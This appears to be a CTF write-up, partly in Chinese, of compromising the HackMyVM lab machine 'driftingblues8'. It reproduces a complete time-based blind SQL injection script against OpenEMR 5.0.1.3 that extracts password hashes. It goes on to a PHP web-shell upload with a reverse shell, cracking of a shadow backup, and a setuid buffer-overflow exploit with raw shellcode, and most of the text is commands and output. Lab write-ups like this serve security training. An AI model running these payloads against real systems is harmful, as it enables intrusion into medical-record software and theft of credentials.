---
date: 2025-02-03T16:34:50+08:00
title : 'HackMyVM-driftingblues8'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ cat nmapscan/nmap_tcp
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.38 ((Debian))
| http-title: OpenEMR Login
|_Requested resource was interface/login/login.php?site=default
|_http-server-header: Apache/2.4.38 (Debian)
MAC Address: 08:00:27:86:C0:39 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)

$ gobuster dir -u http://192.168.1.63/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x html,php,txt,zip -t 40
===============================================================
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://192.168.1.63/
[+] Method:                  GET
[+] Threads:                 40
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.6
[+] Extensions:              html,php,txt,zip
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/.html                (Status: 403) [Size: 277]
/.php                 (Status: 403) [Size: 277]
/index.php            (Status: 302) [Size: 0] [--> interface/login/login.php?site=default]
/images               (Status: 301) [Size: 313] [--> http://192.168.1.63/images/]
/templates            (Status: 301) [Size: 316] [--> http://192.168.1.63/templates/]
/services             (Status: 301) [Size: 315] [--> http://192.168.1.63/services/]
/modules              (Status: 301) [Size: 314] [--> http://192.168.1.63/modules/]
/common               (Status: 301) [Size: 313] [--> http://192.168.1.63/common/]
/library              (Status: 301) [Size: 314] [--> http://192.168.1.63/library/]
/public               (Status: 301) [Size: 313] [--> http://192.168.1.63/public/]
/version.php          (Status: 200) [Size: 0]
/admin.php            (Status: 200) [Size: 937]
/portal               (Status: 301) [Size: 313] [--> http://192.168.1.63/portal/]
/tests                (Status: 301) [Size: 312] [--> http://192.168.1.63/tests/]
/sites                (Status: 301) [Size: 312] [--> http://192.168.1.63/sites/]
/custom               (Status: 301) [Size: 313] [--> http://192.168.1.63/custom/]
/contrib              (Status: 301) [Size: 314] [--> http://192.168.1.63/contrib/]
/interface            (Status: 301) [Size: 316] [--> http://192.168.1.63/interface/]
/vendor               (Status: 301) [Size: 313] [--> http://192.168.1.63/vendor/]
/config               (Status: 301) [Size: 313] [--> http://192.168.1.63/config/]
/setup.php            (Status: 200) [Size: 1214]
/Documentation        (Status: 301) [Size: 320] [--> http://192.168.1.63/Documentation/]
/sql                  (Status: 301) [Size: 310] [--> http://192.168.1.63/sql/]
/controller.php       (Status: 200) [Size: 37]
/LICENSE              (Status: 200) [Size: 35147]
/ci                   (Status: 301) [Size: 309] [--> http://192.168.1.63/ci/]
/cloud                (Status: 301) [Size: 312] [--> http://192.168.1.63/cloud/]
/ccr                  (Status: 301) [Size: 310] [--> http://192.168.1.63/ccr/]
/patients             (Status: 301) [Size: 315] [--> http://192.168.1.63/patients/]

$ git clone https://github.com/raskolnikov90/OpenEMR-5.0.1.3-Authentication-Bypass-Time-Based-SQLi-Exploit.git
```

可以根据这个文件内容进行手工注入

```text
$ cat openemrsqli.py
#!/usr/bin/python3
import sys
import requests
import string
import time

def main(addr):
    session = requests.session()
    check_vuln_url = f"http://{addr}/portal/account/register.php"
    check_vuln = session.get(check_vuln_url).text
    if "Enter email address to receive registration." in check_vuln:
        print('[+] Host Vulnerable. Proceeding exploit')
    url = f"http://{addr}/portal/find_appt_popup_user.php?catid="
    flag = ""
    header = {
        'Referer': check_vuln_url
    }
    password_len = 80
    for i in range(1, password_len):
        for c in "$./" + string.ascii_lowercase + string.ascii_uppercase + string.digits:
            h = hex(ord(c))[2:]
            query = "1' AND HEX(SUBSTR((SELECT password from users_secure LIMIT 0,1), "+ str(i) +",1))='" + h + "' AND sleep(3) -- -"
            start = time.time()
            r = session.get(url+query, headers=header)
            end = time.time()
            if ((end - start) > 2):
                flag += c
                print(flag)
                break
    print(f"[+] Hash:" + flag)

if __name__ == "__main__":
    if len(sys.argv) == 1:
        print(f"Usage: {sys.argv[0]} MACHINE_IP:PORT")
        sys.exit(0)
    main(sys.argv[1])

$ python3 openemrsqli.py 192.168.1.63:80
$2a$05$.tDgmjTxSmOz8ena6MnN3.2E049sE5jUaknc7aRqOOdQHLX61F.p.

$ wget http://192.168.1.63/wordlist.txt
$ john --wordlist=wordlist.txt hash
.:.yarrak.:.31   (?)
```

登录进来

```text
http://192.168.1.63/interface/super/manage_site_files.php

/var/www/html/sites/default/images
```

直接上传 php 就可以

```text
$ curl http://192.168.1.63/sites/default/images/1.php
$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.1.32] from (UNKNOWN) [192.168.1.63] 59540
Linux driftingblues 4.19.0-16-686-pae #1 SMP Debian 4.19.181-1 (2021-03-19) i686 GNU/Linux
 08:37:33 up  1:51,  0 users,  load average: 19.49, 22.92, 22.50
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
uid=33(www-data) gid=33(www-data) groups=33(www-data)
/bin/sh: 0: can't access tty; job control turned off
$

www-data@driftingblues:/var/backups$ cat shadow.backup
root:$6$sqBC8Bk02qmul3ER$kysvb1LR5uywwKRc/KQcmOMALcqd0NhHnU1Wbr9NRs9iz7WHwWqGkxKYRhadI3FWo3csX1BdQPHg33gwGVgMp.:18742:0:99999:7:::
...
clapton:$6$/eeR7/4JGbeM7nwc$hANgsvO09hCCMkV5HiWsjTTS7NMOZ4tm8/s4uzyZxLau2CSX7eEwjgcbfwcdvLV.XccVW5QuysP/9JBjMkdXT/:18742:0:99999:7:::

$ john --wordlist=/usr/share/wordlists/rockyou.txt shadow.hash
dragonsblood     (clapton)

www-data@driftingblues:/var/backups$ su clapton
Password: dragonsblood

clapton@driftingblues:/var/backups$ id
uid=1000(clapton) gid=1000(clapton) groups=1000(clapton)

clapton@driftingblues:~$ cat user.txt
96716B8151B1682C5285BC99DD4E95C2

clapton@driftingblues:~$ strings waytoroot
td
/lib/ld-linux.so.2
libc.so.6
...
GCC: (Debian 8.3.0-6) 8.3.0
/usr/lib/gcc/i686-linux-gnu/8/include
/usr/include/i386-linux-gnu/bits
/usr/include/i386-linux-gnu/bits/types
/usr/include
...
argv
GNU C17 8.3.0 -mtune=generic -march=i686 -g -fno-stack-protector
_IO_FILE
unsigned char
...

clapton@driftingblues:~$ ls -la
total 1444
drwx------ 4 clapton clapton    4096 Feb  6 08:54 .
drwxr-xr-x 3 root    root       4096 Apr 25  2021 ..
-rw------- 1 clapton clapton     229 Feb  6 08:56 .bash_history
drwx------ 3 clapton clapton    4096 Feb  6 08:47 .gnupg
drwx------ 2 clapton clapton    4096 Feb  6 08:54 .ssh
-rw-r--r-- 1 clapton clapton      32 Apr 25  2021 user.txt
-rwsr-xr-x 1 root    root      17824 Apr 25  2021 waytoroot
-rw-r--r-- 1 clapton clapton 1431736 Apr 25  2021 wordlist.txt

clapton@driftingblues:~$ scp wordlist.txt dingtom@192.168.1.32:/home/dingtom
$ john --wordlist=wordlist.txt shadow.hash
.:.yarak.:.      (root)

root@driftingblues:~# cat root.txt
E8E7040D825E1F345A617E0E6612444
```

或者:

如前所述，存在堆栈溢出，因为程序使用 strcpy（） 将 argv[1] 复制到堆栈上的变量，而不执行任何检查。

逻辑会规定我们传递足够的数据来覆盖 EIP 备份（二进制文件为 32 位），并且在对代码执行 RET 指令时，我们会跳转到我们将放置在环境变量中的 shellcode。

哦，对了，堆栈在系统上不是随机的，可以很好地执行并且不受堆栈保护器保护。简单易行！

但是，代码不在 function 中，而是在 main 中，这可能解释了有点奇怪的 postlog。

问题是 RET 之前0x565561f3 地址的指令：

我们的溢出将覆盖局部变量，即 EBP 以下的地址

ESP（指向堆栈顶部的指针）被 EBP-8 覆盖，然后用作 POPer 3 寄存器的参考。

然后使用其中一个寄存器 ECX 来计算 ESP 的新地址

因此，当我们到达 RET 时，堆栈的地址已经改变，在其顶部不再有应该指向我们的 shellcode 的地址

用我们控制的地址（例如，对应于环境变量的内存地址）覆盖 EBP-8 中包含的值

在这个地址设置一个假的堆栈帧（所以在环境中，因为这就是我们所拥有的），这将允许 3 个 POP 指令工作

这些 POP 以及最终 RET 检索到的值将对应于我们的 shellcode 的地址（我们也将使用 nopsled）

我希望我可以通过重用寄存器的值来编写更可靠的漏洞利用代码，除了只有 ECX 很有趣，并且没有小工具将其用于 JMP 或 CALL。

```text
clapton@driftingblues:~$ export SHELLCODE=`python -c "print '\x90' *100 + '\x31\xC0\x31\xDB\x31\xC9\x53\x68\x6E\x2F\x73\x68\x68\x2F\x2F\x62\x69\x89\xE3\x66\xB9\xFE\x10\x66\x81\xE9\x01\x07\xB0\x0F\xCD\x80\xB0\x0
1\xCD\x80'"`
clapton@driftingblues:~$ ./mygetenv SHELLCODE
SHELLCODE: 0xbffffde5
clapton@driftingblues:~$ export ADDRESS=`python -c "print '\xef\xfd\xff\xbf'*30 " `
clapton@driftingblues:~$ ./mygetenv ADDRESS
ADDRESS: 0xbffffefc
clapton@driftingblues:~$ ./waytoroot `python -c "print '\x04\xff\xff\xbf' * 30"`
hahaha silly hacker!
clapton@driftingblues:~$ ls -l /bin/dash
-rwsrwxr-x 1 root root 132820 Jan 17  2019 /bin/dash
clapton@driftingblues:~$ /bin/dash -p
# id
uid=1000(clapton) gid=1000(clapton) euid=0(root) groups=1000(clapton)
```
